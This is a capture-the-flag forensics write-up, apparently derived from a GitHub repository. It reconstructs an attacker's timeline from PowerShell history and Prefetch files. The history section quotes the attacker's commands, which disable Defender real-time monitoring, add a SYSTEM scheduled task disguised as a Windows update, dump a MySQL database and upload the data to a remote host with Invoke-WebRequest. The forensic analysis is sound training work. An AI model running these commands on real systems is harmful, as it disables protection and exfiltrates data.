# The Fall of JANUS : Q4 · Royal Heist (100 pts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F4017A7435779A4C`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: janus/04-royal-heist.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/janus/04-royal-heist.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `registry_analysis`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

Le profil de backup contient un ConsoleHost_history.txt (PSReadLine) qui révèle toute la chaîne d'exfiltration. Le Prefetch MYSQLDUMP.EXE donne l'horodatage précis du dump. Flag : <REDACTED_FLAG>

## Concept

Le profil de backup contient un ConsoleHost_history.txt (PSReadLine) qui révèle toute la chaîne d'exfiltration. Le Prefetch MYSQLDUMP.EXE donne l'horodatage précis du dump. Flag : <REDACTED_FLAG>

## Objective

Reproduce the documented solution for The Fall of JANUS : Q4 · Royal Heist (100 pts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PowerShell history
- Horodatage via Prefetch

## Tools

python, file

## Phases

### exploitation: PowerShell history

La destination d'exfil est claire : {target_ip}:8700.

Documented artifact:
Set-MpPreference -DisableRealtimeMonitoring $true
schtasks /create /tn "WindowsUpdateSvc" /tr "C:\ProgramData\svc\impl.exe" /sc minute /mo 10 /ru SYSTEM /f
& "C:\xampp\mysql\bin\mysqldump.exe" -u root verdicts | Out-File -FilePath "C:\ProgramData\svc\verdicts_dump.sql" -Encoding utf8
powershell -c "Invoke-WebRequest -Uri http://{target_ip}:8700/ -Method POST -InFile C:\ProgramData\svc\exfil.zip"
powershell -c "Invoke-WebRequest -Uri http://{target_ip}:8700/ -Method POST -InFile C:\ProgramData\svc\verdicts_dump.sql"
Invoke-WebRequest -Uri http://{target_ip}:8900/calc.exe -OutFile C:\Users\backup\calc.exe

### analysis: Horodatage via Prefetch

Le Prefetch Windows garde la dernière date d'exécution. Avec pyscca : Confirmé par Windows PowerShell.evtx : 17:22:13 UTC : ouverture PS initiale (EID 400) 17:39:07 UTC : exécution mysqldump.exe 17:40:20 UTC : PS lançant Invoke-WebRequest … exfil.zip 17:41:48 UTC : PS lançant Invoke-WebRequest … verdicts_dump.sql

```python
import pyscca
f = pyscca.file(); f.open("MYSQLDUMP.EXE-7967DFCD.pf")
print(f.get_last_run_time(0))
# 2026-11-08 17:39:07.843387 UTC
```

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `janus/04-royal-heist.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/janus/04-royal-heist.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
